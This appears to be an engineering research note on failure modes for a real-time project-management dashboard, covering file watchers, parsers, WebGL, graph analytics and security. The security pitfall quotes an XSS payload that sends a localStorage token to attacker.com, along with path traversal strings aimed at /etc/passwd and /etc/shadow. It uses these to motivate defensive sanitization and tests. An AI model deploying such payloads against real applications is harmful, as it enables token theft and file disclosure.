# Domain Pitfalls: Real-Time Visual Project Management Dashboard

**Domain:** Real-time visual project management dashboard for GSD (`gsd-core`) projects  
**Researched:** 2026-11-10  
**Overall Confidence:** HIGH (Verified against `gsd-core` ADRs 1372, 1577, 1817, Three.js WebGL resource contracts, Node.js filesystem semantics, and cross-platform container mount behaviors)

---

## Executive Summary

Building `gsd-viz` as a real-time visual dashboard over dynamic `.planning/` directories introduces severe runtime edge cases that standard static dashboards never encounter. The system simultaneously operates as a filesystem observer, an AST parser of living agent workspaces, a high-density 2D/3D rendering engine, and an automated dependency analytics auditor. 

During active GSD agent runs (such as `/gsd-execute-phase`), multiple subagents execute concurrent file writes, atomic renames, and intermediate git updates. Naive file watchers drop events across Docker desktop mounts or crash Node.js via inotify limits. Parsers encounter partially written files, lock contention, and unescaped YAML frontmatter. Real-time graph simulations can thrash, explode into infinite kinetic oscillation, or crash browser tabs via uncollected WebGL context leaks. Furthermore, rendered markdown links and dynamic previews can expose the host filesystem or introduce cross-site scripting (XSS) vectors.

This document systematically analyzes real-world failure modes, edge cases, and pitfalls across all five architectural pillars, providing concrete mitigations and an implementation-ready mitigation matrix.

---

## Critical Pitfalls

Mistakes that cause system crashes, data corruption, UI lockups, or architectural rewrites.

### Pitfall 1: Non-Atomic Writes & Parser Lock Contention During Agent Execution Storms
- **What goes wrong:** While an AI agent (or user) runs `/gsd-execute-phase`, files like `.planning/STATE.md`, `ROADMAP.md`, and `*-PLAN.md` are rapidly updated. A file read triggered immediately by an OS file change event yields an empty buffer (0 bytes) or truncated content, causing `YAMLException: unexpected end of stream` or empty graph renders. On Windows hosts, concurrent reads without shared file flags fail immediately with `EBUSY: resource busy or locked` or `EPERM: operation not permitted`.
- **Why it happens:** Standard file writing tools often truncate a file before streaming new content, or perform multi-chunk write operations lasting 5–50ms. If `gsd-viz` reads immediately on the first inotify/ReadDirectoryChangesW event, it intercepts the transient uncommitted state. Additionally, Windows enforces mandatory locking by default if another process holds an exclusive handle.
- **Consequences:** The dashboard crashes or blanks out views, displays false "project corrupted" alerts, or caches corrupted state until manually restarted.
- **Prevention:** 
  1. Implement a **read retry loop with exponential backoff and jitter** (e.g., 3 retries at 15ms, 45ms, 120ms) catching `EBUSY`, `EPERM`, and parser syntax errors.
  2. Implement **integrity pre-checks**: do not dispatch a parse update to frontend state if the buffer length is 0 or if frontmatter delimiters (`---`) are unclosed. Retain the last known valid AST in cache (`stale-while-revalidate`).
  3. On Windows file reading, open file descriptors with `fs.open(path, 'r', fs.constants.O_RDONLY)` and handle transient locks cleanly.
- **Detection:** Watcher logs showing `YAMLException: unexpected end of stream` followed 100ms later by valid parses; spikes in `EBUSY` errors during active agent workflows.

### Pitfall 2: Docker Volume Host-to-Container Inotify Dropouts & WSL2 Polling Thrash
- **What goes wrong:** When `gsd-viz` runs inside a Docker container mounting the host's `.planning/` directory via a bind mount (`-v ./workspace:/workspace`), file modifications made by the host (or host-side CLI agents) are never delivered to the containerized watcher, or arrive with multi-second latency. Conversely, enabling naive polling (`usePolling: true`) across the whole mounted workspace spikes host CPU usage to 100% and rapidly drains battery on laptops.
- **Why it happens:** Docker Desktop on Windows and macOS uses virtualization translation layers (WSL2 9P/virtiofs on Windows; VirtioFS / gRPC-FUSE on macOS). Inotify kernel events generated on the host OS do not reliably bridge through virtiofs/9P into container namespaces, particularly during high-frequency write bursts. Naive polling recursively stats every file in large repositories (`node_modules`, `.git`, build output), incurring extreme CPU overhead.
- **Consequences:** The dashboard becomes desynchronized from disk; developers see stale phase progress and must manually reload or restart the container. Alternatively, the containerized daemon causes severe local development performance lag.
- **Prevention:**
  1. Configure `chokidar` with a **strictly scoped watch target**: watch *only* `/workspace/.planning` and ignore everything else (`.git`, `node_modules`, `dist`, temp files).
  2. Implement an **adaptive hybrid watcher**: enable polling *only* inside container environments (`IS_DOCKER=true`), using an optimized polling interval (e.g., `interval: 350`, `binaryInterval: 1000`) and `awaitWriteFinish: { stabilityThreshold: 200, pollInterval: 50 }`.
  3. Expose an explicit lightweight HTTP ping endpoint (`POST /api/events/refresh`) so CLI hooks or host tools can signal immediate invalidation without waiting for polling intervals.
- **Detection:** Files modified on host disk do not trigger SSE/WebSocket events in browser within 500ms; `docker stats` indicates the Node.js container is utilizing >50% CPU while idle.

### Pitfall 3: WebGL Context Exhaustion and Uncollected GPU VRAM Leaks
- **What goes wrong:** In 3D spatial views (Three.js / React Three Fiber / `3d-force-graph`), toggling between 2D Kanban, Gantt, and 3D Universe views, or switching browser tabs repeatedly, causes the 3D scene to permanently turn black or crash with the error: `WARNING: Too many active WebGL contexts. Oldest context will be lost` or `WebGL: CONTEXT_LOST_WEBGL`.
- **Why it happens:** Web browsers limit active WebGL contexts per origin (typically 8 to 16). Each time a component mounts a new `<Canvas>` without completely releasing the old one, a new context is allocated. Furthermore, Three.js does not garbage collect GPU memory automatically when JavaScript objects are dereferenced; every `BufferGeometry`, `Material`, `Texture`, and `WebGLRenderTarget` must be explicitly disposed of via `.dispose()`.
- **Consequences:** The entire visualization engine degrades; 3D scenes fail to render until the user completely reloads or restarts the browser tab.
- **Prevention:**
  1. Maintain a **single persistent WebGL canvas instance** or canvas pool rather than unmounting and recreating `<Canvas>` elements during tab/view switches (toggle visibility/render loop instead of DOM destruction).
  2. Implement a strict **recursive scene disposal helper** on component unmount: traverse all objects in the scene graph and invoke `.geometry.dispose()`, `.material.dispose()`, and `.texture.dispose()`.
  3. Listen for the `webglcontextlost` and `webglcontextrestored` DOM events on the canvas, cancel the active `requestAnimationFrame` loop, and recreate resources on restore.
- **Detection:** DevTools Performance tab shows detached canvas elements and steadily climbing JS heap / GPU process memory; console logs report `WebGL context was lost`.

### Pitfall 4: Client-Side DOM Saturation & Force Simulation Convergence Stalls at Scale
- **What goes wrong:** Large projects with 30+ phases, 150+ plans, and hundreds of tasks cause 2D graph views (React Flow) and 3D force graphs to drop to single-digit framerates (<10 FPS). When navigating or dragging nodes, the force simulation enters an infinite kinetic bounce (nodes shaking and never coming to rest), locking the browser main thread.
- **Why it happens:** React Flow renders nodes as full HTML DOM elements. When node counts exceed 300–500, browser style recalculations, composite layers, and DOM layout thrashing overwhelm the main thread. In force-directed graphs (d3-force / 3d-force-graph), default alpha decay parameters (`alphaDecay(0.0228)`) and high repulsive forces (`charge`) fail to settle when graphs have dense hubs or high cyclic cross-links, causing perpetual simulation ticks on the UI thread.
- **Consequences:** Extreme UI lag, frozen mouse interactions, browser "Page Unresponsive" warnings, and high client CPU consumption.
- **Prevention:**
  1. For 2D dependency networks above 250 nodes, implement **dynamic engine switching or level-of-detail (LOD) culling**: use AntV G6 (Canvas/WebGL) for macro project-wide dependency DAGs, and reserve React Flow for scoped, phase-level drill-downs.
  2. Offload force simulation physics to a **dedicated Web Worker** (`d3-force` running in worker thread), transmitting only `(x, y, z)` coordinates to the main thread via SharedArrayBuffer or transferable TypedArrays.
  3. Tune simulation settling: enforce a hard tick cap (e.g. 300 iterations max), configure aggressive cooldown (`alphaTarget(0)`, `alphaMin(0.001)`), and clamp repulsive forces with Barnes-Hut theta (`theta(0.8)`).
- **Detection:** Chrome Performance profiler flags massive `Recalculate Style` blocks over 50ms; force graph nodes continuously vibrate indefinitely without reaching an equilibrium state.

### Pitfall 5: Spurious Circular Dependency Detection via Cross-Hierarchy Graph Traversal
- **What goes wrong:** The dashboard's contextual analytics engine triggers urgent "Circular Dependency Block" alerts across the project, but inspection shows no actual deadlock.
- **Why it happens:** GSD projects are strictly hierarchical: Milestones contain Phases, Phases contain Plans, Plans contain Tasks. Additionally, artifacts reference each other across levels (e.g. Phase 2 depends on Phase 1 completion, but Plan 1.2 references Milestone 2 requirements or retrospective notes). If the dependency extraction engine flattens all references into a single untyped directed graph `(A -> B)`, cross-level structural and contextual links synthesize false positive directed cycles.
- **Consequences:** Alert fatigue; developers dismiss all dependency alerts as broken noise, missing real blockers.
- **Prevention:**
  1. Enforce **strictly typed edge classification** in the dependency graph:
     - `BLOCKS` (Hard execution blocker: Phase -> Phase, or Plan -> Plan within a phase)
     - `CONTAINS` (Structural hierarchy: Milestone -> Phase -> Plan -> Task)
     - `REFERENCES` (Informational context: Plan -> Requirement / ADR / Verification doc)
  2. Run Tarjan's or Johnson's strongly connected components (SCC) cycle-detection algorithms **exclusively over `BLOCKS` edges** within the same hierarchical tier.
  3. Prohibit cross-hierarchy cycle queries unless explicitly projecting a flattened scheduling DAG.
- **Detection:** Users report circular dependency warnings between a completed Phase and an active Plan; analytics test suites fail on bidirectional documentation references.

### Pitfall 6: Unsanitized Markdown Preview Execution & Host Filesystem Path Traversal
- **What goes wrong:** An attacker or malicious prompt injection payload inside a `.planning/` file (e.g. `[System Config](../../../../etc/passwd)` or `<img src=x onerror=fetch('http://attacker.com/?leak='+localStorage.token)>`) executes when opened in the formatted markdown preview drawer. In containerized or local server setups, API endpoints like `GET /api/fs/read?path=...` allow arbitrary host file reading.
- **Why it happens:** Markdown preview components (such as `react-markdown` or raw `marked`) by default allow inline HTML, `javascript:` pseudoprotocols, and unchecked relative links. On the backend, naive `path.join(workspaceRoot, userPath)` does not prevent directory traversal if `userPath` begins with `/` or contains multiple `../` segments.
- **Consequences:** Remote code execution (RCE) via XSS in developer browsers, leakage of host environmental tokens, SSH keys, or arbitrary source code extraction.
- **Prevention:**
  1. **Canonical Path Sandboxing:**
     ```typescript
     function resolveSafeWorkspacePath(workspaceRoot: string, targetPath: string): string {
       const canonicalRoot = fs.realpathSync(path.resolve(workspaceRoot));
       const resolvedPath = path.resolve(canonicalRoot, targetPath);
       const canonicalTarget = fs.existsSync(resolvedPath) ? fs.realpathSync(resolvedPath) : resolvedPath;
       if (!canonicalTarget.startsWith(canonicalRoot + path.sep) && canonicalTarget !== canonicalRoot) {
         throw new Error(`Access Denied: Path traversal outside workspace boundary: ${targetPath}`);
       }
       return canonicalTarget;
     }
     ```
  2. **HTML Sanitization & CSP:** Pass all rendered markdown through `DOMPurify` with a strict tag whitelist (`ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'a', 'code', 'pre', 'p', 'h1', 'h2', 'h3', 'h4', 'ul', 'ol', 'li', 'table', 'thead', 'tbody', 'tr', 'th', 'td', 'blockquote']`). Disallow raw `script`, `iframe`, `object`, and strip non-http(s)/non-relative URI schemes on links.
  3. Deploy strict `Content-Security-Policy` HTTP headers restricting scripts to self.
- **Detection:** Security test suites with traversal payloads (`../../../../etc/shadow`, `..\..\..\Windows\win.ini`) succeed in retrieving data; XSS payloads execute alert dialogs.

---

## Moderate Pitfalls

Failure modes causing degraded UX, confusing state drift, or runaway background noise.

### Pitfall 7: Frontmatter vs. Body State Divergence in `STATE.md`
- **What goes wrong:** The visualizer displays conflicting status metrics (e.g. Header shows "Phase 3: In Progress", but Kanban board displays "Phase 4: Executing").
- **Why it happens:** In `gsd-core` (governed by ADR-3408 and ADR-3473), `.planning/STATE.md` maintains dual state: YAML frontmatter (machine-readable fields) and Markdown body tables (e.g. `### Current Position`, `### Session Continuity`). Certain CLI commands or user hand-edits update only the Markdown body, while other automated hooks update only frontmatter keys.
- **Prevention:**
  1. Implement a **dual-layer reconciliation parser** in `gsd-viz` adhering to `gsd-core` precedence: frontmatter values take precedence for automated status (`status`, `active_phase`, `current_plan`), but if frontmatter is missing, fall back to the section parser.
  2. Compute a drift indicator: if `frontmatter.status !== body.status`, display an amber diagnostic badge in the UI ("State divergence detected between frontmatter and body").
- **Detection:** Automated tests asserting equality between frontmatter state fields and parsed body section values trigger warnings on legacy template fixtures.

### Pitfall 8: Flapping Alerts & Notification Storms During Multi-File Plan Generation
- **What goes wrong:** During `gsd-plan-phase` or code generation runs, 50+ alerts ("Missing verification plan", "Task missing assignee", "Unresolved dependency") flood the UI notification feed within 10 seconds, only to disappear seconds later.
- **Why it happens:** Agent workflows write files incrementally. For example, a plan file is created before its verification test file is generated. If the analytics engine executes synchronously on every single file change event, it triggers alarms on transient incomplete states.
- **Prevention:**
  1. Implement **alert debouncing and state dampening (hysteresis)**: an alert must persist for a stabilization window (e.g., 3.5 seconds) before being promoted to an active notification.
  2. Implement **alert consolidation & fingerprinting**: aggregate alerts by Phase or Milestone (e.g. "Phase 3: 4 incomplete plan dependencies" instead of 4 separate push toasts).
  3. Suppress secondary warnings if a parent container is explicitly in an active `executing` or `planning` state.
- **Detection:** UI notification counter increments and decrements rapidly during CLI tool runs; notification history log grows by hundreds of items per minute.

### Pitfall 9: Chokidar Watcher Desynchronization from Atomic File Renames (.tmp -> target)
- **What goes wrong:** Certain editors and command-line tools write new file contents by creating a temporary file (e.g. `STATE.md.tmp.12345`) and atomically renaming it over the target file (`STATE.md`). The file watcher emits an `unlink` event followed by an `add` event, but the dashboard treats the `unlink` as permanent deletion, removing the phase or plan from the UI and flashing an empty state.
- **Why it happens:** Atomic rename replaces the underlying filesystem inode. Naive watchers emit `unlink` for the old inode. If the dashboard handles `unlink` immediately without debouncing, it strips the item from the state store before the subsequent `add` event is processed.
- **Prevention:**
  1. In `chokidar`, configure `atomic: true` (or custom debounce window of 150ms).
  2. When an `unlink` event occurs on a tracked planning document, mark it as `pending_deletion` in an in-memory queue. Only commit the deletion if no corresponding `add` or `change` event occurs for that path within 300ms.
- **Detection:** Flashing UI components where cards disappear and reappear in a fraction of a second when saving files in VS Code or running automated scripts.

### Pitfall 10: Inotify File Watcher Exhaustion (`ENOSPC`) in Monorepos and Nested Node Trees
- **What goes wrong:** Launching `gsd-viz` on Linux or inside Linux containers in a large repository immediately crashes the process with `Error: watch ... ENOSPC (System limit for number of file watchers reached)`.
- **Why it happens:** The default Linux kernel limit (`fs.inotify.max_user_watches`) is often set to 8192 or 65536. If `gsd-viz` initializes `chokidar` on the project root without explicit ignores, chokidar attaches inotify descriptors to every subdirectory in `node_modules`, `.git`, `.venv`, and `dist`, exhausting the descriptor table instantly.
- **Prevention:**
  1. Never watch the workspace root recursively. Target **only the explicit subdirectories**: `c:\Users\C-Fu\Documents\gsd-viz\.planning` and `.planning/phases`.
  2. Add hard-coded non-configurable ignore patterns:
     ```typescript
     ignored: [
       '**/node_modules/**',
       '**/.git/**',
       '**/dist/**',
       '**/build/**',
       '**/.next/**',
       '**/*.tmp*',
       '**/~*'
     ]
     ```
  3. Catch `ENOSPC` during watcher startup, log a descriptive diagnostic message instructing how to increase system limits (`sysctl fs.inotify.max_user_watches`), and gracefully fall back to polling.
- **Detection:** Process crashes immediately upon startup on Ubuntu/Debian/CI environments with `Error: watch ENOSPC`.

### Pitfall 11: AST Parser Crashes on Malformed Frontmatter & Unescaped YAML Characters
- **What goes wrong:** A plan document containing a title like `title: Fix: The "unhandled" exception in auth` or containing unquoted template variables like `var: ${ENV_KEY}` causes `yaml.load()` or `gray-matter` to throw an unhandled parse exception, crashing the API request.
- **Why it happens:** YAML specifications forbid unquoted colons `:` in values and have strict rules regarding unescaped double quotes and tab indentation. Developers and LLMs frequently write semi-valid YAML into markdown frontmatter.
- **Prevention:**
  1. Wrap all YAML parsing in safe wrappers that catch syntax errors without terminating request pipelines.
  2. Implement a **fault-tolerant frontmatter fallback parser**: if `yaml.parse()` fails, run a resilient line-by-line regex extractor (e.g. `/^([a-zA-Z0-9_-]+):\s*(.*)$/`) that extracts known scalar keys (`status`, `phase`, `plan`) while logging a lint warning.
  3. Never allow frontmatter parser errors to propagate as 500 HTTP server crashes; return `{ data: null, error: 'Malformed YAML', rawContent }`.
- **Detection:** Log records showing uncaught `YAMLException` stack traces; UI displaying blank white screens for specific phase cards.

### Pitfall 12: Secret Token Exfiltration via Visualized Discussion Logs and Git Diffs
- **What goes wrong:** A user or agent pastes a command containing an API key (e.g. `OPENAI_API_KEY=sk-...`, GitHub PATs, AWS credentials) into `.planning/discussion-log.md` or a commit message. `gsd-viz` renders this in cleartext on shared team dashboards or projector screens.
- **Why it happens:** Planning files and discussion logs serve as living project scratchpads and frequently capture raw command outputs. Dashboards without redaction layers broadcast these secrets to any connected viewer.
- **Prevention:**
  1. Implement an automated **regex secret scrubber** on the backend serializer before streaming markdown contents or diffs to the client:
     - High-entropy tokens: `/(?:sk-[a-zA-Z0-9]{32,}|ghp_[a-zA-Z0-9]{36}|xox[baprs]-[a-zA-Z0-9-]+|AKIA[0-9A-Z]{16})/g`
     - Common header patterns: `/(?:Authorization:\s*Bearer\s+)[^\s]+/gi` -> `Authorization: Bearer [REDACTED]`
  2. Add an eye toggle in the UI: secrets are masked by default with `[REDACTED SECRET]` chips and require explicit user click to reveal locally.
- **Detection:** Ingestion tests parsing fixtures with dummy keys verify that serialized JSON responses never contain plain API key strings.

---

## Minor Pitfalls

Cosmetic glitches, mild performance degradation, and cross-platform edge cases.

### Pitfall 13: Mixed CRLF/LF Line Endings Breaking Character-Offset Splices
- **What goes wrong:** On Windows, markdown files formatted with CRLF (`\r\n`) cause heading parsers or section replacement utilities (such as ADR-1372 `replaceSection`) to miscalculate character offsets by 1 byte per line, corrupting markdown content or truncating headers.
- **Prevention:** Normalize all incoming file contents in memory to LF (`\n`) before tokenizing headings and computing byte/character spans, or use CRLF-aware tokenizers as mandated by `gsd-core` ADR-1372.
- **Detection:** Unit tests run on Windows runners produce off-by-one substring extractions compared to Linux CI.

### Pitfall 14: Windows vs. POSIX Path Delimiter Duplication in Multi-Platform Workspaces
- **What goes wrong:** File paths in `.planning/` artifacts use POSIX slashes (`phases/01-init/PLAN.md`), but Node.js on Windows produces backslashes (`phases\01-init\PLAN.md`). Tree views create duplicate folders or fail to associate plans with their parent phases.
- **Prevention:** Normalize all internal IDs, edge references, and URL routes to canonical forward-slash POSIX format (`path.posix.normalize(p.replace(/\\/g, '/'))`).
- **Detection:** Tree view renders both a `phases` folder and a `phases\` folder; node click handlers fail to resolve targets on Windows.

### Pitfall 15: Disconnected Subgraph Drifting and Kinetic Explosion in 3D Force Spaces
- **What goes wrong:** In 3D spatial phase universe mode, isolated or newly initialized phases without dependencies drift millions of coordinate units away into deep space, or collide violently and shoot off the screen.
- **Prevention:** Apply a gentle centering gravitational force (`force('center', d3.forceCenter(0, 0, 0))` and `force('x', d3.forceX(0).strength(0.05))`) and clamp maximum kinetic velocity per tick (`node.vx = Math.max(-10, Math.min(10, node.vx))`).
- **Detection:** Camera controls lose focus; bounding sphere calculations return `Infinity` or `NaN`.

### Pitfall 16: CSS Variable Theme Switching Canvas Desync
- **What goes wrong:** When switching between themes (e.g. Cyberpunk to Crisp Paper), HTML UI elements update instantly via Tailwind CSS variables, but Canvas/WebGL nodes retain old hex colors, resulting in illegible, low-contrast text.
- **Prevention:** Subscribe the Canvas/Three.js rendering engine directly to the active theme context store; force a canvas palette repaint and material color update upon theme change events.
- **Detection:** Black text rendered on dark background or white text rendered on crisp paper after selecting a new theme.

---

## Deep-Dive Analysis by Subsystem

### 1. Markdown & AST Parsing Deep Dive

#### Challenge: Handling Non-Uniform & Dynamic Markdown Under Agent Writes
`gsd-core` generates structured markdown artifacts across multiple distinct document types:
- `STATE.md`: Frontmatter-driven living project memory (ADR-1769, ADR-1817).
- `ROADMAP.md`: Phase definitions, phase dependencies, progress tables, milestones.
- `*-PLAN.md`: Task lists with checkboxes (`- [ ]`, `- [x]`), dependencies, execution waves.
- `*-SUMMARY.md`: Completed phase summaries, decisions, metrics.

```
[Agent Execution Burst]
         │
         ▼
[File Write / Truncate] ──(Incomplete buffer)──► [Parser Hook] ──► 💥 Syntax Error
         │                                              │
  (5-50ms window)                               (Retry / Backoff)
         │                                              │
         ▼                                              ▼
[Atomic Flush to Disk] ─────────────────────────► [Valid AST Cached]
```

#### Syntax Drift Across `gsd-core` Versions
Older `gsd-core` repositories use legacy schemas:
- `gsd_state_version` missing or `'0.9'`
- Phase identifiers formatted as integers (`1`, `2`) versus strings (`"01"`, `"04.5"`)
- Checkbox formats using uppercase `[X]` vs lowercase `[x]` vs asterisks `* [ ]`
- Heading depth changes (`## Phase 1` vs `### Phase 1`)

**Mitigation Rule:**
The parser must adhere to the **Markdown Sectionizer Seam** pattern specified in `gsd-core` ADR-1372:
- State-machine fenced code stripper (never naive regex ```` ```[\s\S]*?``` ```` which fails on nested backticks).
- ATX heading tokenizer extracting `{ level, text, line, offset }`.
- Tolerant bullet iterator supporting `-`, `*`, `+`, `1.`, and checkbox variants (`[ ]`, `[x]`, `[X]`, `[-]`).
- Never fail the entire project parse on a single malformed plan; isolate failures to the individual node and flag it with an `error` badge.

---

### 2. File Watching & Container Volume Deep Dive

#### Docker Mount Dynamics Across Operating Systems
| Host OS | Docker Virtualization Backend | Inotify Behavior Over Bind Mounts | Latency / Pitfall |
|---------|-------------------------------|-----------------------------------|-------------------|
| **Linux** | Native kernel bind mount | Native kernel inotify events delivered instantly | Can hit `max_user_watches` system limit |
| **Windows** | WSL2 (9P or virtiofs) | Inotify events frequently dropped during bursts | Events delayed 1-5s or lost entirely |
| **macOS** | VirtioFS / gRPC-FUSE | FSEvents translated to inotify, bursts coalesced | High CPU on recursive deep watches |

#### Debounce & Event Coalescence Strategy
A single agent tool action (e.g. completing a task) typically touches 3–5 files in 100ms (`STATE.md`, `PLAN.md`, `git-log`, `discussion-log.md`).

```typescript
// Architectural Pattern: Coalesced Event Queue
class CoalescedWatcherQueue {
  private pendingUpdates = new Set<string>();
  private debounceTimer: NodeJS.Timeout | null = null;
  private readonly windowMs = 250;

  constructor(private onFlush: (paths: string[]) => Promise<void>) {}

  public enqueue(filePath: string) {
    this.pendingUpdates.add(filePath);
    if (this.debounceTimer) clearTimeout(this.debounceTimer);

    this.debounceTimer = setTimeout(async () => {
      const paths = Array.from(this.pendingUpdates);
      this.pendingUpdates.clear();
      this.debounceTimer = null;
      await this.onFlush(paths);
    }, this.windowMs);
  }
}
```

---

### 3. 2D/3D Graph & WebGL Rendering Deep Dive

#### WebGL Disposal Contract
When unmounting Three.js scenes, failing to cleanly dispose of every linked resource leaks GPU buffers until WebGL crashes.

```typescript
// Architectural Pattern: Recursive Three.js Resource Deallocation
export function cleanThreeScene(scene: THREE.Scene, renderer: THREE.WebGLRenderer) {
  scene.traverse((obj) => {
    if ((obj as THREE.Mesh).isMesh) {
      const mesh = obj as THREE.Mesh;
      if (mesh.geometry) mesh.geometry.dispose();
      if (mesh.material) {
        if (Array.isArray(mesh.material)) {
          mesh.material.forEach((mat) => disposeMaterial(mat));
        } else {
          disposeMaterial(mesh.material);
        }
      }
    }
  });
  renderer.dispose();
  renderer.forceContextLoss();
}

function disposeMaterial(mat: THREE.Material) {
  mat.dispose();
  // Dispose all bound textures
  for (const key of Object.keys(mat)) {
    const value = (mat as any)[key];
    if (value && typeof value === 'object' && 'minFilter' in value) {
      (value as THREE.Texture).dispose();
    }
  }
}
```

#### Dual 2D Rendering Strategy: React Flow vs. AntV G6
- **Small to Medium Graphs (<200 nodes):** Use React Flow (`@xyflow/react`). Allows custom HTML/Tailwind cards, rich input controls, interactive task checkboxes, and detailed status badges.
- **Large Macro DAGs (>200 nodes):** Switch to AntV G6 with Canvas/WebGL pipeline. Provides viewport culling, hardware-accelerated panning, and hierarchical sub-graph collapsing without DOM overhead.

---

### 4. Alert Fatigue & Dependency Graph Analytics Deep Dive

#### Circular Blocker Detection Algorithm
A true circular blocker occurs when `Phase A -> blocks -> Phase B` and `Phase B -> blocks -> Phase A`. Spurious cycles occur when documentation or requirement links are included in cycle traversals.

```
[Strict Hierarchical Separation]
Phase Layer (Macro DAG):     Phase 1 ──(blocks)──► Phase 2 ──(blocks)──► Phase 3
                                ▲                                            │
                                └────────────────(INVALID CYCLE)─────────────┘

Plan Layer (Micro DAG):      Plan 1.1 ──(blocks)──► Plan 1.2
                                   │                      ▲
                                   └──────(references)────┘ (Informational: NOT A BLOCKER)
```

**Cycle Detection Rules:**
1. Extract adjacency list `G = (V, E)` where `E` contains *only* edges with `type === 'BLOCKS'` and `status !== 'completed'`.
2. Apply Tarjan's Strongly Connected Components algorithm.
3. If any SCC contains `> 1` vertex, verify that no node in the cycle is already in a `completed` state. If a node is completed, the block is satisfied and not an active cycle.
4. Format alerts with the exact cycle path: `Phase 2 -> Phase 4 -> Phase 2`.

---

### 5. Security & Filesystem Boundary Deep Dive

#### Canonical Path Sandboxing Implementation
Any endpoint reading files on behalf of preview drawers, git history inspections, or markdown links must validate paths against the realpath of the project root.

```typescript
// Concrete Implementation: Path Sanitization Seam
import path from 'node:path';
import fs from 'node:fs';

export function assertSafeWorkspacePath(workspaceRoot: string, requestedRelativeOrAbsPath: string): string {
  const rootReal = fs.realpathSync(path.resolve(workspaceRoot));
  const candidate = path.isAbsolute(requestedRelativeOrAbsPath)
    ? path.resolve(requestedRelativeOrAbsPath)
    : path.resolve(rootReal, requestedRelativeOrAbsPath);

  if (!fs.existsSync(candidate)) {
    throw new Error(`File not found: ${requestedRelativeOrAbsPath}`);
  }

  const candidateReal = fs.realpathSync(candidate);
  if (!candidateReal.startsWith(rootReal + path.sep) && candidateReal !== rootReal) {
    throw new Error(`Security Violation: Path traversal outside workspace boundary.`);
  }

  return candidateReal;
}
```

---

## Mitigation Matrix

| # | Subsystem | Failure Mode / Issue | Likelihood | Impact | Concrete Mitigation Strategy |
|---|-----------|----------------------|------------|--------|------------------------------|
| **1** | Markdown/AST | Partial read during concurrent agent writes | HIGH | HIGH | Implement retry loop with exponential backoff on `EBUSY`/`EPERM`; validate frontmatter delimiters before cache commit; stale-while-revalidate fallback. |
| **2** | Markdown/AST | Malformed YAML frontmatter syntax errors | HIGH | MEDIUM | Safe-load wrapper with resilient regex key-value fallback; report lint diagnostics without crashing API or blanking UI. |
| **3** | Markdown/AST | Frontmatter vs. Body text state divergence | HIGH | MEDIUM | Follow `gsd-core` ADR-3408/ADR-3473 precedence; compute drift score; surface amber badge in UI if out of sync. |
| **4** | Markdown/AST | Mixed CRLF/LF line endings on Windows | MEDIUM | LOW | Normalize incoming content buffers to `\n` in memory before computing character spans and section tokenization. |
| **5** | File Watcher | Docker host-to-container inotify event dropping | HIGH | HIGH | Enable polling in Docker environments (`interval: 350ms`); scope watches strictly to `.planning/`; provide manual HTTP refresh endpoint. |
| **6** | File Watcher | Linux inotify limit exhaustion (`ENOSPC`) | MEDIUM | HIGH | Enforce strict ignore list (`node_modules`, `.git`, `dist`); never watch repo root recursively; catch `ENOSPC` with graceful fallback. |
| **7** | File Watcher | Atomic rename treated as permanent file deletion | HIGH | MEDIUM | Configure `chokidar.atomic: true`; buffer `unlink` events for 300ms before removing entities from state store. |
| **8** | File Watcher | Watcher storm during active agent runs | HIGH | MEDIUM | Coalesce filesystem events in a sliding 250ms debounce queue; batch graph re-calculations. |
| **9** | WebGL / 3D | WebGL context loss on tab switch / sleep | HIGH | HIGH | Maintain persistent canvas instance; listen to `webglcontextlost`/`restored`; pause render loops when tab is hidden. |
| **10** | WebGL / 3D | Canvas & Three.js GPU memory leaks on view toggles | HIGH | HIGH | Implement recursive `.dispose()` on geometries, materials, and textures during React unmount cycles. |
| **11** | Graph Engine | DOM layout thrashing in 2D graphs (>300 nodes) | MEDIUM | HIGH | Implement dual-engine strategy: React Flow for local phase views, AntV G6 (Canvas/WebGL) for macro project DAGs. |
| **12** | Graph Engine | Force-graph infinite kinetic oscillation & freeze | MEDIUM | MEDIUM | Offload d3-force to Web Worker; configure `alphaDecay(0.0228)`, `alphaMin(0.001)`, and Barnes-Hut approximation (`theta: 0.8`). |
| **13** | Alerting | False positive circular dependency loops | HIGH | HIGH | Distinguish `BLOCKS` vs `REFERENCES` edges; run cycle detection exclusively across typed blockers at the same hierarchical tier. |
| **14** | Alerting | Runaway alert storms during multi-file plan creation | HIGH | MEDIUM | Apply 3.5s hysteresis stabilization window before promoting alerts to notifications; consolidate notifications by Phase. |
| **15** | Security | Path traversal via relative markdown links | MEDIUM | CRITICAL | Canonical `realpathSync` sandbox validation verifying all target paths reside strictly within `workspaceRoot`. |
| **16** | Security | Arbitrary code execution / XSS via preview drawers | MEDIUM | CRITICAL | Sanitize all rendered HTML using `DOMPurify` with strict tag/attribute allowlist; enforce strict Content Security Policy. |
| **17** | Security | Cleartext secret exposure in logs and commit diffs | MEDIUM | HIGH | Automatic regex scrubber masking tokens (`sk-*`, `ghp_*`, Bearer tokens) with interactive click-to-reveal. |
| **18** | Multi-Platform | Backslash vs forward-slash path desynchronization | HIGH | LOW | Normalize all internal IDs, edge routes, and keys to POSIX forward slashes (`/`). |

---

## Phase-Specific Warnings for Roadmap

| Roadmap Phase | High-Risk Pitfall Area | Critical Pre-Condition / Guard | Verification Gate |
|---------------|------------------------|--------------------------------|-------------------|
| **Phase 1: Ingestion & Parser Core** | Partial writes, malformed YAML, path traversal | Must implement safe AST wrapper with retry backoff and canonical realpath sandboxing | Fuzz tests with truncated markdown and traversal paths (`../../etc/passwd`) |
| **Phase 2: File Watching & Realtime Bus** | Docker inotify dropouts, `ENOSPC`, event storms | Coalesced 250ms debounce queue; hybrid polling inside Docker; strictly scoped watch targets | Load test simulating 200 rapid file writes in `.planning/` during an agent run |
| **Phase 3: 2D Multi-View Suite (Kanban/Flow)** | DOM node explosion, atomic rename flicker | Viewport culling or Canvas fallback for >300 nodes; 300ms unlink delay buffer | Render 500-node synthetic DAG; assert sustained 60 FPS on pan/zoom |
| **Phase 4: 3D Universe (Three.js)** | WebGL context loss, un-disposed GPU memory | Singleton canvas or recursive scene graph disposal; Web Worker force physics | 50 consecutive view switches between 2D and 3D; assert zero WebGL context leaks |
| **Phase 5: Graph Analytics & Alerting** | Spurious circular dependency loops, alert storms | Strictly typed edge schemas (`BLOCKS` vs `REFERENCES`); 3.5s alert hysteresis | Synthetic cyclic graph test suite asserting zero false positives on docs/refs |
| **Phase 6: Containerization & Security** | Path traversal, secret leaks, preview XSS | DOMPurify sanitization; CSP headers; regex secret scrubber | Security audit test suite with malicious XSS markdown and secret token strings |

---

